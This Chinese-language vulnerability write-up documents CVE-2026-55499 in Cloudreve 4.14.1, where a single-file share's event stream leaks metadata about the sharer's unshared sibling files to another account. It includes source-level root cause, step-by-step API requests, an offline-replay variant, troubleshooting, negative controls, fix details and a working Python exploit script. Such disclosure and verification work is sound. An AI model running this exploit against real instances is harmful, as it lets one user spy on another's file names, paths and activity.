# Cloudreve 4.14.1 单文件分享事件流跨账号泄露未分享兄弟文件元数据（CVE-2026-55499）

## 1. 根因（4.14.1，三条拼起来才成立）

1. `service/explorer/events.go`：`m.List(...)` 之后**没有**判断 `SingleFileView` 就直接 `eventHub.Subscribe(parent.ID())`。
2. `pkg/filemanager/fs/dbfs/share_navigator.go` 的 `Root()`：
   ```go
   if n.shareRoot.Type() == types.FileTypeFile {
       n.singleFileShare = true
       n.shareRoot = n.shareRoot.Parent
   }
   ```
   单文件分享时把 shareRoot 换成**分享者的父目录**，于是订阅 topic 变成分享者目录的 hashed id。
3. `pkg/filemanager/fs/dbfs/events.go` 的 `getEligibleSubscriber`：只用
   `subscriber.ID() == requestInfo.ClientID` 排除发布者自己的连接，**没有 owner / 权限过滤**。

=> 任何能访问该单文件分享的人（含自己注册的第二个账号），订阅事件流后就能收到分享者目录下所有变更。

## 2. 前置条件

- Cloudreve **4.14.x**（4.17.0 已修）；站点开放注册或已有任意普通账号（接收方不需要任何分享权限）。
- 两个账号：A = 分享者（能建目录/文件/分享）；B = 接收方（普通注册账号即可）。
- 一个分享者的目录，里面同时放「要被分享的文件」和「不打算分享的兄弟文件」。

## 3. 复现步骤（全部为 JSON API，Bearer token）

### 3.1 A 登录取 token
```http
POST /api/v4/session/token HTTP/1.1
Host: <target>
Content-Type: application/json

{"email":"<A_EMAIL>","password":"<A_PASSWORD>"}
```
判据：`200 {"code":0,"data":{"token":{"access_token":"..."},"user":{"id":"<A_UID>"}}}`

### 3.2 A 建目录（记下返回的 hashed id，后面事件 topic 就是它）
```http
POST /api/v4/file/create HTTP/1.1
Authorization: Bearer <A_TOKEN>
X-Cr-Client-Id: <A_UUID>
Content-Type: application/json

{"uri":"cloudreve://my/d55499","type":"folder"}
```
回显：`{"code":0,"data":{"id":"B4YUr","name":"d55499","path":"cloudreve://my/d55499"}}`

### 3.3 A 往目录里放：分享文件 + 未分享兄弟文件
```http
POST /api/v4/file/create   {"uri":"cloudreve://my/d55499/file_shared.txt","type":"file"}
POST /api/v4/file/create   {"uri":"cloudreve://my/d55499/sibling_secret.txt","type":"file"}
PUT  /api/v4/file/content?uri=cloudreve%3A%2F%2Fmy%2Fd55499%2Fsibling_secret.txt
     body=<任意内容>
```
记下未被分享文件返回的 hashed id（本例 `9JwC7`）——它是判定泄露的锚点。

### 3.4 A 只对 file_shared.txt 建单文件分享
```http
PUT /api/v4/share HTTP/1.1
Authorization: Bearer <A_TOKEN>
X-Cr-Client-Id: <A_UUID>
Content-Type: application/json

{"uri":"cloudreve://my/d55499/file_shared.txt","is_private":false,"share_view":false,"show_readme":false,"expire":0}
```
回显：`{"code":0,"data":"https://<target>/s/<shareId>"}`

### 3.5 B 登录后看分享根（确认 parent 泄露了分享者目录 id）
```http
GET /api/v4/file?uri=cloudreve%3A%2F%2F<shareId>%40share&page=1&page_size=10
Authorization: Bearer <B_TOKEN>
```
回显关键点：
```json
{"code":0,"data":{"files":[{"name":"file_shared.txt"}],
 "parent":{"id":"B4YUr"},"single_file_view":true}}
```
`parent.id` 与 3.2 的目录 id 一致，说明 topic 已指向分享者父目录。

### 3.6 B 订阅事件流（核心动作）
```http
GET /api/v4/file/events?uri=cloudreve%3A%2F%2F<shareId>%40share HTTP/1.1
Accept: text/event-stream
Authorization: Bearer <B_TOKEN>
X-Cr-Client-Id: <B_UUID>          # 必须与 A 不同，否则被 getEligibleSubscriber 的自身排除逻辑吃掉
```
4.14.1 回显：`200`，流首帧 `event:subscribed` / `data:<nil>`。
4.17.0 回显：`CodeNoPermissionErr`，message `Event subscriptions are not supported on this view` —— 用它做版本修复判据。

实现上一条 `curl -N` 或 python `requests(stream=True)` 挂着读即可（SSE 长连接）。

### 3.7 触发泄露：A 操作未分享的兄弟文件
```http
POST /api/v4/file/create
{"uri":"cloudreve://my/d55499/sib3_secret.txt","type":"file"}
```
B 的 SSE 侧立刻出现：
```
event:event
data:{"type":"create","file_id":"kdquz","from":"/sib3_secret.txt","to":""}
```
`file_id` 是服务端新生成的 hashed id，`from` 是相对路径 —— 未分享文件被完整暴露。

### 3.8 离线缓冲同样回流（更隐蔽的窃听方式）
1. B 断开 SSE 约 4s；
2. 期间 A 对未分享文件做 create / rename / move / delete（例如移动到子目录 `sub5832/` 并改名）；
3. B 用**同一个** `X-Cr-Client-Id` 重连同一 uri。

回显：
```
event:resumed
event:event data:{"type":"create","file_id":"Mjpio","from":"/sib2_secret.txt"}
event:event data:{"type":"delete","file_id":"9JwC7","from":"/sub5832/sibling_secret_RENAMED.txt"}
```
即改名目标路径、目录结构变化也被泄露。只要 client id 固定，就能持续收离线事件。

## 4. 判据 / 危害边界（重要，别把 medium 吹成 critical）

- 成立判据：B（与 A 无任何权限关系的独立账号）在 SSE 上收到 `from` 指向**未分享文件**的事件。
- 阴性对照（必须做，用于确认只是元数据）：
  ```http
  GET /api/v4/file?uri=cloudreve%3A%2F%2FB4YUr                -> {"code":-1}
  GET /api/v4/file?uri=cloudreve%3A%2F%2Fmy%2FB4YUr           -> 40016 Path not exist
  GET /api/v4/file?uri=cloudreve%3A%2F%2F<shareId>%40share%2Fsib3_secret.txt -> 40016
  GET /api/v4/file/content?uri=cloudreve%3A%2F%2F<shareId>%40share%2Fsib3_secret.txt -> 404 page not found
  ```
  说明用 parent id 无法列目录、经 share 路径无法越权读内容 => 只有元数据泄露。
- 泄露内容：文件/目录名、相对路径、hashed id（可用于构造后续请求）、rename/move 的新旧位置、删除动作与时间顺序。
- 实战价值：目录结构测绘、敏感文件名发现（备份名、密钥名、客户名单目录）、变更时序侧信道（知道对方何时在整理文件）。

## 5. 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 订阅返回 `CodeNoPermissionErr` / 无 `event:subscribed` | 目标 ≥ 4.17.0，已修复 |
| SSE 连上但收不到任何事件 | 用了分享本身的 uri 而不是 `%40share` 形式；或 A 与 B 的 `X-Cr-Client-Id` 相同被自身排除 |
| `40016 Path not exist` | shareId 错、分享已过期/私有、或把 hashed id 当 shareId 用 |
| 只收到已分享文件的变更 | 分享是「整目录分享」而非单文件分享 —— 该场景不触发此 bug（单文件分享才走 `singleFileShare` 分支） |
| 重连没有 `event:resumed` | client id 变了，离线缓冲按 client id 维度存，必须固定 |
| 400 / 401 | token 过期；Cloudreve token 需要 `Authorization: Bearer`，不是 Cookie |

## 6. 一键判定脚本骨架（python）
```python
import json, uuid, requests, threading, sys

BASE = "https://<target>"
def tok(email, pw):
    r = requests.post(f"{BASE}/api/v4/session/token", json={"email": email, "password": pw}, timeout=15)
    return r.json()["data"]["token"]["access_token"]

A = tok("<A_EMAIL>", "<A_PASSWORD>")
B = tok("<B_EMAIL>", "<B_PASSWORD>")
a_cid, b_cid = str(uuid.uuid4()), str(uuid.uuid4())
hA = {"Authorization": f"Bearer {A}", "X-Cr-Client-Id": a_cid}
hB = {"Authorization": f"Bearer {B}", "X-Cr-Client-Id": b_cid}

d = requests.post(f"{BASE}/api/v4/file/create", headers=hA, json={"uri": "cloudreve://my/pt_share", "type": "folder"}).json()["data"]
for n in ("shared.txt", "secret_sibling.txt"):
    requests.post(f"{BASE}/api/v4/file/create", headers=hA, json={"uri": f"cloudreve://my/pt_share/{n}", "type": "file"})
sid = requests.put(f"{BASE}/api/v4/share", headers=hA, json={"uri": "cloudreve://my/pt_share/shared.txt",
      "is_private": False, "share_view": False, "show_readme": False, "expire": 0}).json()["data"].split("/s/")[-1]
print("shareId", sid, "parent", d["id"])

def listener():
    r = requests.get(f"{BASE}/api/v4/file/events", headers={**hB, "Accept": "text/event-stream"},
                     params={"uri": f"cloudreve://{sid}@share"}, stream=True, timeout=90)
    print("status", r.status_code)
    for line in r.iter_lines(decode_unicode=True):
        if line: print("SSE>", line)

threading.Thread(target=listener, daemon=True).start()
import time; time.sleep(3)
r = requests.post(f"{BASE}/api/v4/file/create", headers=hA, json={"uri": "cloudreve://my/pt_share/leak_probe.txt", "type": "file"})
print("create ->", r.json()["data"])
time.sleep(5)
```
判据：输出里出现 `{"type":"create","from":"/leak_probe.txt"}` 即成立（该文件名从未出现在分享中）。

## 7. 参考
- 静态：`service/explorer/events.go`、`pkg/filemanager/fs/dbfs/share_navigator.go`（Root）、`pkg/filemanager/fs/dbfs/events.go`（getEligibleSubscriber）
- 修复：4.17.0 起对 SingleFileView 拒绝事件订阅（`Event subscriptions are not supported on this view`）